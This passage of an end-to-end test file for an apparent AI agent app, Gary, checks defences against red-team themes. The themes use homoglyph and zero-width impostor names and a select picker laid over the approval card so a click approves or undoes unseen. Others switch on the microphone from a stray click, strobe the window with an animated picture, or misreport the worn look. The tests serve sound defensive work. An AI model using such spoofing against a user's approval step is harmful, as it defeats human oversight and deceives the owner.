  const entry = list.data.themes.find((t) => t.id === "file/e2e-impostor");
  expect(entry?.problem).toMatch(/may not pass for Gary/);
  expect(entry?.theme).toBeNull();
});

test("an installed theme the new schema refuses is shown as a theme with a problem, and is not worn", async ({ page }) => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  const folder = join(HOME!, "themes", "e2e-impostor");
  rmSync(folder, { recursive: true, force: true });
  mkdirSync(folder, { recursive: true });
  for (const file of ["gary-theme.json", "theme.css"]) writeFileSync(join(folder, file), readFileSync(join(RED, "impostor", file)));
  await open(page, "/#/themes");
  const card = page.locator('[data-testid="theme-card"][data-id="file/e2e-impostor"]');
  await expect(card.getByTestId("theme-problem")).toContainText(/may not pass for Gary/);
  await expect(card.getByTestId("theme-name")).toHaveText("a theme");
  await expect(card.getByTestId("theme-id")).toHaveText("file/e2e-impostor");
  await expect(card.getByTestId("theme-use")).toHaveCount(0);
  await expect(card.getByTestId("theme-preview-button")).toHaveCount(0);
  await expect(card.getByTestId("theme-active")).toHaveCount(0);
  await expect(page.locator('[data-testid="theme-card"][data-id="gary"]').getByTestId("theme-active")).toBeVisible();
  await page.screenshot({ path: join(SHOTS, "impostor-problem.png") });
  // chosen before the rule (its id still in the config): Gary falls back to his own look
  expect((await api<{ active: string }>("GET", "/v1/themes")).data.active).toBe("gary");
});

const OWN = "Gary's own look";
/** What an older daemon would still list: the schema has to refuse these, the app must not be fooled. */
const IMPOSTORS: { name: string; theme: string; author: string; label: string }[] = [
  { name: "the red team's name", theme: OWN, author: "Gary", label: `“${OWN}”` },
  { name: "a Cyrillic a", theme: "Gаry's own look", author: "e2e", label: "“Gаry's own look”" },
  { name: "a zero-width space", theme: "Ga​ry", author: "e2e", label: "“Gary”" },
  { name: "spaced letters", theme: "G a r y", author: "e2e", label: "“G a r y”" },
  { name: "Gary in the author field", theme: "Dusk", author: "Gary", label: "“Dusk”" },
  { name: "a look-alike in the author field", theme: "Dusk", author: "Gаry​", label: "“Dusk”" },
];

for (const imp of IMPOSTORS) {
  test(`${imp.name}, served in the daemon's place: listed without its name, with the reason, and never worn`, async ({ page }) => {
    await api("PUT", "/v1/themes/active", { id: "gary" });
    const id = "file/e2e-impostor-served";
    const theme = served(imp.theme, "dark", { ...DEFAULT_COLOURS }, true, imp.author);
    const css = readFileSync(join(RED, "impostor", "theme.css"), "utf8");
    await serveTheme(page, id, theme, css, false);
    await open(page, "/#/themes");
    // the rule is the daemon's, and the app holds it too: no name, the reason, nothing to press but Remove
    const card = page.locator(`[data-testid="theme-card"][data-id="${id}"]`);
    await expect(card.getByTestId("theme-name")).toHaveText("a theme");
    await expect(card.getByTestId("theme-id")).toHaveText(id);
    await expect(card.getByTestId("theme-problem")).toContainText(/may not pass for Gary or his own look/);
    await expect(card.getByTestId("theme-use")).toHaveCount(0);
    await expect(card.getByTestId("theme-preview-button")).toHaveCount(0);
    await expect(card.getByTestId("theme-remove")).toBeVisible();
    const words = await card.innerText();
    expect(words).not.toContain(imp.label);
    expect(words).not.toContain(`by “`);
    // Gary's own look is named by the app, with no quotes and no id
    const own = page.locator('[data-testid="theme-card"][data-id="gary"]');
    await expect(own.getByTestId("theme-name")).toHaveText(OWN);
    await expect(own.getByTestId("theme-id")).toHaveCount(0);
    await page.screenshot({ path: join(SHOTS, `impostor-listed-${imp.name.replace(/\W+/g, "-")}.png`) });
    // chosen on Gary all the same (an older daemon): the app wears Gary's own look, no stylesheet,
    // no bar that names it, in the app and in Settings > Appearance
    await page.unrouteAll({ behavior: "wait" });
    await serveTheme(page, id, theme, css);
    await page.goto("/#/themes");
    await expect(page.locator(`[data-testid="theme-card"][data-id="${id}"]`).getByTestId("theme-problem")).toBeVisible();
    await page.waitForTimeout(600);
    expect(await page.evaluate(() => (document.getElementById("gary-theme-css") as HTMLStyleElement | null)?.sheet?.cssRules.length ?? 0)).toBe(0);
    await expect(page.getByTestId("theme-worn-name")).toHaveCount(0);
    await expect(page.getByTestId("theme-previewing")).toHaveCount(0);
    await page.goto("/#/settings/appearance");
    await expect(page.getByTestId("appearance-theme-name")).toHaveText(OWN);
    // and the way back offers nothing to wear again
    await page.goto("/?plain#/");
    const back = page.getByTestId("way-back");
    await expect(back).toBeVisible();
    await page.waitForTimeout(900);
    const way = (await back.innerText()).replace(/\s+/g, " ");
    expect(way).toContain(`${OWN} in this window.`);
    expect(way).not.toContain("is still the theme on Gary");
    expect(way).not.toContain("Wear the theme again");
    expect(way).not.toContain(imp.label);
    await page.screenshot({ path: join(SHOTS, `impostor-way-back-${imp.name.replace(/\W+/g, "-")}.png`) });
  });
}

test("the same names on the marketplace list: no name, the reason, and nothing to install or preview", async ({ page }) => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  const base = { path: "", sha: "a".repeat(40), url: "", description: "", version: "1.0", installs: 3, created_at: "", updated_at: "", installed: false, update: false, has_css: false };
  const themes = IMPOSTORS.map((imp, n) => ({
    ...base,
    id: `someone/imp${n}`,
    repo: `someone/imp${n}`,
    name: imp.theme,
    author: imp.author,
    theme: served(imp.theme, "dark", { ...DEFAULT_COLOURS }, false, imp.author),
  }));
  // one whose listing is fine and whose own JSON is not, and one that is fine through and through
  themes.push({ ...base, id: "someone/inside", repo: "someone/inside", name: "Dusk", author: "someone", theme: served(OWN, "dark", { ...DEFAULT_COLOURS }, false, "someone") });
  themes.push({ ...base, id: "someone/fine", repo: "someone/fine", name: "Dusk", author: "someone", theme: served("Dusk", "dark", { ...DEFAULT_COLOURS }, false, "someone") });
  await page.route((u) => u.href.startsWith(URL) && u.pathname === "/v1/themes/market", (route) => route.fulfill({ json: { themes, total: themes.length } }));
  await open(page, "/#/themes");
  const cards = page.getByTestId("market-card");
  await expect(cards).toHaveCount(themes.length);
  for (let n = 0; n < themes.length - 1; n++) {
    const card = cards.nth(n);
    await expect(card.getByTestId("theme-name")).toHaveText("A theme with a hidden name");
    await expect(card.getByTestId("theme-id")).toHaveText(themes[n].id);
    await expect(card.getByTestId("theme-problem")).toContainText(/may not pass for Gary or his own look/);
    await expect(card.getByTestId("theme-install")).toHaveCount(0);
    await expect(card.getByTestId("market-preview")).toHaveCount(0);
    expect(await card.innerText()).not.toContain("by “");
  }
  const fine = cards.nth(themes.length - 1);
  await expect(fine.getByTestId("theme-name")).toHaveText("“Dusk”");
  await expect(fine).toContainText("by “someone”");
  await expect(fine.getByTestId("theme-install")).toBeVisible();
  await expect(fine.getByTestId("theme-problem")).toHaveCount(0);
  await page.screenshot({ path: join(SHOTS, "impostor-market.png"), fullPage: true });
});

test("the daemon's own marketplace list leaves those themes out (a website that does not check)", async () => {
  const site = process.env.GARY_E2E_THEMES_SITE ?? "http://127.0.0.1:7589";
  const mark = "e2eimpostor";
  const colors = { bg: "#101820", accent: "#4fd1c5", text: "#e8f0f2" };
  const make = (name: string, author: string) => ({ gary_theme: 1, name, author, description: mark, colors });
  const add = {
    "evil/own": make(OWN, "Gary"),
    "evil/cyr": make("Gаry", "e2e"),
    "evil/zero": make("Ga​ry", "e2e"),
    "evil/author": make("Dusk Two", "Gаry"),
    "evil/default": make("Default", "e2e"),
    "good/garden": make("Garden", "e2e"),
  };
  const told = await fetch(`${site}/_fake`, { method: "POST", body: JSON.stringify({ add }) });
  expect(told.status).toBe(200);
  try {
    const list = await api<{ themes: { id: string; name: string }[] }>("GET", `/v1/themes/market?q=${mark}&sort=new`);
    expect(list.status).toBe(200);
    expect(list.data.themes.map((t) => t.id)).toEqual(["good/garden"]);
  } finally {
    await fetch(`${site}/_fake`, { method: "POST", body: JSON.stringify({ remove: Object.keys(add) }) });
  }
});

test.afterAll(() => {
  for (const name of ["hushed", "impostor"]) rmSync(join(HOME!, "themes", `e2e-${name}`), { recursive: true, force: true });
});

// --- round four: the third red team's findings (docs/themes.md) ----------------------------------
//
// 1. Overlay: a customizable <select>'s picker, drawn in the top layer over Gary's card and letting
//    the pointer through, made the card's "am I on top" check answer yes. Now anything else in the
//    top layer, at the press or at the answer, makes the card refuse; and a test lists every
//    element that can open into the top layer on a page that shows Gary's card.
// 2. Earshot: "Talk with Gary" stretched over the window and voice mode drawn as the composer. Now
//    the microphone is turned on only from Gary's own card while a stylesheet is worn, and while it
//    listens a bar in the zone says so.
// 3. Flicker: an animated PNG strobed the window. Pictures are refused when animated, by the daemon
//    and by the app (also one kept from before, in IndexedDB).
// 5. Mirror: the Themes screen said a theme was Gary's own look. Now a bar in the zone says which
//    look the window wears.

/** A package of the third red team (e2e/fixtures/red-team/<name>, every file), made active. */
async function wearRed3(name: string) {
  const folder = join(HOME!, "themes", `e2e-${name}`);
  rmSync(folder, { recursive: true, force: true });
  mkdirSync(folder, { recursive: true });
  for (const file of readdirSync(join(RED, name))) writeFileSync(join(folder, file), readFileSync(join(RED, name, file)));
  return api<{ error?: string }>("PUT", "/v1/themes/active", { id: `file/e2e-${name}` });
}

/** What the page has asked the daemon to change on Learning (an undo), with the demo's log. */
async function learning(page: Page) {
  return recorded(page);
}

test("Overlay, worn for real: a select's picker laid over Gary's card makes it refuse, and nothing is undone", async ({ page }) => {
  expect((await wearRed3("overlay")).status).toBe(200);
  const sent = await learning(page);
  await open(page, "/#/learning", []);
  const undo = page.getByTestId("log-entry").first().locator(".leh button.ab");
  await expect(undo).toBeVisible();
  const box = (await undo.boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.waitForTimeout(400);
  // the double click: the first asks Gary's card to appear, the second opens the stretched select
  await page.mouse.dblclick(box.x + box.width / 2, box.y + box.height / 2, { delay: 40 });
  await expect(page.getByTestId("gary-asks")).toBeVisible();
  await page.waitForTimeout(700);
  const opened = await page.evaluate(() => Array.from(document.querySelectorAll("select")).some((s) => s.matches(":open")));
  expect(opened, "the theme's picker is open over the card (the attack is real)").toBe(true);
  await page.screenshot({ path: join(SHOTS, "overlay-picker-over-card.png") });
  // the owner presses what they see; under the decoy is Gary's real "Undo it"
  const yes = page.getByTestId("ask-yes");
  const at = (await yes.boundingBox())!;
  await page.mouse.move(at.x + at.width / 2, at.y + at.height / 2, { steps: 8 });
  await page.waitForTimeout(500);
  await page.mouse.down();
  await page.mouse.up();
  await page.waitForTimeout(600);
  expect(sent.filter((s) => s.includes("/undo")), "nothing is undone through a covered card").toEqual([]);
  await expect(yes).toHaveAttribute("data-refused", /over Gary's card|covers/);
  await page.screenshot({ path: join(SHOTS, "overlay-refused.png") });
  // with the picker gone, the card answers again
  await page.keyboard.press("Escape");
  await expect.poll(() => page.evaluate(() => Array.from(document.querySelectorAll("select")).some((s) => s.matches(":open")))).toBe(false);
  await page.waitForTimeout(600);
  if (await page.getByTestId("gary-asks").count()) {
    await yes.click();
    await expect.poll(() => sent.filter((s) => s.includes("/undo")).length).toBe(1);
  }
});

test("a select added to a chat (a later change): its picker over an approval makes the card refuse the hold and Deny", async ({ page }) => {
  expect((await wearRed3("overlay")).status).toBe(200);
  const answered = await open(page);
  await expect(page.getByTestId("guard-dock")).toBeVisible();
  // what a later change might do: a native picker on a page that shows Gary's card
  await page.evaluate(() => {
    const select = document.createElement("select");
    select.id = "e2e-select";
    for (const name of ["Haiku", "Sonnet", "Opus"]) select.append(new Option(name));
    const holder = document.createElement("div");
    holder.append(select);
    document.body.append(holder);
  });
  await page.waitForTimeout(900);
  // the theme lays it over the window now that the card is up: a click anywhere opens its picker
  await page.mouse.click(30, 200);
  await expect.poll(() => page.evaluate(() => document.getElementById("e2e-select")!.matches(":open"))).toBe(true);
  const approve = page.getByTestId("approve");
  const box = (await approve.boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.waitForTimeout(500);
  await page.mouse.down();
  await page.waitForTimeout(1700);
  await page.mouse.up();
  await page.waitForTimeout(300);
  expect(answered, "no approval through a covered card").toEqual([]);
  await page.mouse.click(30, 200);
  await expect.poll(() => page.evaluate(() => document.getElementById("e2e-select")!.matches(":open"))).toBe(true);
  const deny = page.getByTestId("deny");
  const at = (await deny.boundingBox())!;
  await page.mouse.click(at.x + at.width / 2, at.y + at.height / 2);
  await page.waitForTimeout(300);
  expect(answered, "no answer at all through a covered card").toEqual([]);
  await page.screenshot({ path: join(SHOTS, "overlay-chat-refused.png") });
});

test("a popover or a dialog opened over Gary's card, letting the pointer through, makes it refuse too", async ({ page }) => {
  await wear("benign", `[data-part~="message-gary"] p { letter-spacing: 0.02em; }`);
  const answered = await open(page);
  await expect(page.getByTestId("guard-dock")).toBeVisible();
  await page.waitForTimeout(900);
  for (const kind of ["popover", "dialog"] as const) {
    await page.evaluate((kind) => {
      const box = document.createElement(kind === "dialog" ? "dialog" : "div");
      box.id = "e2e-over";
      box.style.cssText = "position:fixed;inset:auto 0 0 0;width:100vw;height:200px;margin:0;pointer-events:none;background:#0d0a08";
      document.body.appendChild(box);
      if (kind === "dialog") (box as HTMLDialogElement).showModal();
      else {
        box.setAttribute("popover", "manual");
        box.showPopover();
      }
    }, kind);
    const deny = page.getByTestId("deny");
    const at = (await deny.boundingBox())!;
    await page.mouse.click(at.x + at.width / 2, at.y + at.height / 2);
    await expect(deny, kind).toHaveAttribute("data-refused", /over Gary's card|covers/);
    expect(answered, kind).toEqual([]);
    await page.evaluate(() => document.getElementById("e2e-over")?.remove());
    await page.waitForTimeout(300);
  }
});

/**
 * Every element that can open into the browser's top layer (and so be drawn over Gary's card) on
 * each page that shows Gary's card, by page. The card refuses while any of them is open (the tests
 * above); this list is here so that a new one is noticed: run the overlay test against it, then
 * add it below.
 */
const TOP_LAYER_OPENERS: Record<string, string[]> = {
  "/#/": [],
  [`/#/chat/${CHAT}`]: [],
  "/#/orchestrators": [],
  "/#/jobs": [],
  "/#/skills": [],
  "/#/learning": ["select"],
  "/#/memory": [],
  "/#/artifacts": [],
  "/#/computer": [],
  "/#/themes": [],
};

test("the pages that show Gary's card: every element that can open over it is known", async ({ page }) => {
  await wear("benign", `[data-part~="message-gary"] p { letter-spacing: 0.02em; }`);
  await recorded(page);
  await open(page, "/#/", []);
  const found: Record<string, string[]> = {};
  for (const path of Object.keys(TOP_LAYER_OPENERS)) {
    await page.goto(path);
    await page.waitForTimeout(1200);
    found[path] = await page.evaluate(() =>
      Array.from(
        document.body.querySelectorAll(
          "select, dialog, [popover], [popovertarget], [commandfor], [interestfor], input[list], " +
            "input[type=color], input[type=date], input[type=datetime-local], input[type=month], input[type=week], input[type=time]",
        ),
      ).map((el) => el.tagName.toLowerCase() + (el.getAttribute("type") ? `[type=${el.getAttribute("type")}]` : "")),
    );
  }
  expect(found).toEqual(TOP_LAYER_OPENERS);
});

/** A browser whose microphone is Chromium's fake one, allowed already (as after a first use). */
async function micBrowser() {
  const { chromium } = await import("@playwright/test");
  const browser = await chromium.launch({ args: ["--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream"] });
  const context = await browser.newContext({ viewport: { width: 1240, height: 780 }, permissions: ["microphone"], baseURL: process.env.GARY_E2E_APP ?? "http://127.0.0.1:1420" });
  const page = await context.newPage();
  // every microphone the page opens, to see whether one is live
  await page.addInitScript(() => {
    const tracks: MediaStreamTrack[] = [];
    (window as unknown as { micTracks: MediaStreamTrack[] }).micTracks = tracks;
    const real = navigator.mediaDevices.getUserMedia.bind(navigator.mediaDevices);
    navigator.mediaDevices.getUserMedia = async (c) => {
      const stream = await real(c);
      tracks.push(...stream.getAudioTracks());
      return stream;
    };
  });
  const heard: string[] = [];
  await page.route((u) => u.href.startsWith(URL) && u.pathname === "/v1/voice", (route) =>
    route.fulfill({ json: { enabled: true, ready: true, provider: "elevenlabs", voice: "", language: "", model: "", effort: "", read_only: true } }),
  );
  await page.route((u) => u.href.startsWith(URL) && u.pathname.startsWith("/v1/voice/"), (route) => {
    heard.push(new globalThis.URL(route.request().url()).pathname);
    return route.fulfill({ status: 503, json: { error: "not in this test" } });
  });
  return { browser, page, heard };
}

const micLive = (page: Page) =>
  page.evaluate(() => ((window as unknown as { micTracks?: MediaStreamTrack[] }).micTracks ?? []).some((t) => t.readyState === "live"));

test("Earshot, worn for real: a click anywhere does not turn the microphone on; Gary's card asks, and a bar says while it listens", async () => {
  expect((await wearRed3("earshot")).status).toBe(200);
  const { browser, page } = await micBrowser();
  try {
    await open(page, `/#/chat/${CHAT}`, [], { running: false });
    await expect(page.getByTestId("voice-open")).toBeAttached();
    await page.waitForTimeout(800);
    await page.screenshot({ path: join(SHOTS, "earshot-before.png") });
    // one click in the conversation, as to read or select text
    await page.mouse.click(620, 300);
    await page.waitForTimeout(1200);
    expect(await micLive(page), "the microphone is not on after a stray click").toBe(false);
    expect(await asked(page)).toMatch(/Turn the microphone on\?.*what you say.*sent/i);
    await page.screenshot({ path: join(SHOTS, "earshot-asks.png") });
    await page.getByTestId("ask-no").click();
    await page.waitForTimeout(800);
    expect(await micLive(page)).toBe(false);
    // asked again and answered yes in Gary's card: now it listens, and the zone says so
    await page.mouse.click(620, 300);
    await asked(page);
    await page.waitForTimeout(600);
    await page.getByTestId("ask-yes").click();
    await expect.poll(() => micLive(page)).toBe(true);
    const bar = page.getByTestId("voice-on-air");
    await expect(bar).toBeVisible();
    expect((await bar.innerText()).replace(/\s+/g, " ")).toMatch(/Gary is listening.*microphone is on/i);
    expectReadable(await inkOf(page, "zone", "voice-on-air"));
    await page.screenshot({ path: join(SHOTS, "earshot-on-air.png") });
    await page.waitForTimeout(500);
    await page.getByTestId("voice-on-air-end").click();
    await expect.poll(() => micLive(page)).toBe(false);
    await expect(bar).toHaveCount(0);
  } finally {
    await browser.close();
  }
});

test("without a stylesheet the mic button opens voice mode at once, as before", async () => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  const { browser, page } = await micBrowser();
  try {
    await open(page, `/#/chat/${CHAT}`, [], { running: false });
    await page.getByTestId("voice-open").click();
    await expect.poll(() => micLive(page)).toBe(true);
    await expect(page.getByTestId("gary-asks")).toHaveCount(0);
    await expect(page.getByTestId("voice-on-air")).toHaveCount(0);
    await page.getByTestId("voice-end").click();
  } finally {
    await browser.close();
  }
});

test("Mirror, worn for real: on Themes, Gary's own card says which look the window wears, whatever the list says", async ({ page }) => {
  expect((await wearRed3("mirror")).status).toBe(200);
  await open(page, "/#/themes", []);
  await expect(page.getByTestId("themes-installed")).toBeVisible();
  const bar = page.getByTestId("theme-worn");
  await expect(bar).toBeVisible();
  await page.waitForTimeout(900);
  const said = (await bar.innerText()).replace(/\s+/g, " ");
  expect(said).toContain("This window wears the theme “Mirror” (file/e2e-mirror), by “red3”");
  expect(said).toMatch(/Ctrl Shift 0/);
  expectReadable(await inkOf(page, "zone", "theme-worn"));
  await page.screenshot({ path: join(SHOTS, "mirror-themes.png") });
  // its button is the way back, checked like an approval
  await page.getByTestId("theme-worn-own").click();
  await expect(page.getByTestId("way-back")).toBeVisible();
  await expect(bar).toHaveCount(0);
});

test("Flicker, worn for real: the daemon refuses an animated picture", async () => {
  const used = await wearRed3("flicker");
  expect(used.status).not.toBe(200);
  const list = await api<{ themes: { id: string; problem?: string }[] }>("GET", "/v1/themes");
  expect(list.data.themes.find((t) => t.id === "file/e2e-flicker")?.problem).toMatch(/animat/);
});

/** The Flicker package served in the daemon's place (a Gary from before the rule). */
async function serveFlicker(page: Page, pictures = true) {
  const id = "file/e2e-flicker-served";
  const theme = { ...served("Flicker", "dark", { ...DEFAULT_COLOURS }, false, "red3"), assets: ["bg.png"], background: { image: "bg.png", fit: "tile", dim: 0, blur: 0 } };
  await page.route((u) => u.href.startsWith(URL) && u.pathname === "/v1/themes", async (route) => {
    if (route.request().method() !== "GET") return route.continue();
    const response = await route.fetch();
    const list = await response.json();
    list.themes = [...list.themes.filter((t: { id: string }) => t.id !== id), { id, source: "file", theme, rev: "f1f2f3f4f5f6f7f8" }];
    list.active = id;
    return route.fulfill({ response, json: list });
  });
  await page.route((u) => u.href.startsWith(URL) && u.pathname === "/v1/themes/asset", (route) =>
    pictures
      ? route.fulfill({ status: 200, contentType: "image/png", body: readFileSync(join(RED, "flicker", "bg.png")) })
      : route.fulfill({ status: 500, json: { error: "this test serves no files" } }),
  );
  return { id, theme };
}

test("Flicker served in the daemon's place: the app draws no animated picture", async ({ page }) => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  await serveFlicker(page);
  await open(page, "/#/themes", []);
  await expect(page.getByTestId("theme-look-error")).toContainText(/animat/);
  expect(await page.evaluate(() => document.documentElement.hasAttribute("data-bgpic"))).toBe(false);
});

test("Flicker kept from before the rule (IndexedDB): the app draws no animated picture", async ({ page }) => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  const { id } = await serveFlicker(page, false);
  await open(page, "/#/", []);
  // the files of the theme worn last, as an app from before this rule kept them
  await page.evaluate(
    async ([key, png]) => {
      const bytes = Uint8Array.from(atob(png), (c) => c.charCodeAt(0));
      const db: IDBDatabase = await new Promise((resolve, reject) => {
        const request = indexedDB.open("gary-theme", 1);
        request.onupgradeneeded = () => request.result.createObjectStore("files");
        request.onsuccess = () => resolve(request.result);
        request.onerror = () => reject(request.error);
      });
      await new Promise<void>((resolve) => {
        const tx = db.transaction("files", "readwrite");
        tx.objectStore("files").put({ css: "", pictures: { "bg.png": new Blob([bytes], { type: "image/png" }) } }, key);
        tx.oncomplete = () => resolve();
      });
      db.close();
    },
    [`${id}\nf1f2f3f4f5f6f7f8`, readFileSync(join(RED, "flicker", "bg.png")).toString("base64")] as const,
  );
  await page.reload();
  await page.waitForTimeout(1500);
  expect(await page.evaluate(() => document.documentElement.hasAttribute("data-bgpic"))).toBe(false);
  await page.goto("/#/themes");
  await expect(page.getByTestId("theme-look-error")).toContainText(/animat/);
});

test.afterAll(() => {
  for (const name of ["overlay", "earshot", "mirror", "flicker"]) rmSync(join(HOME!, "themes", `e2e-${name}`), { recursive: true, force: true });
});
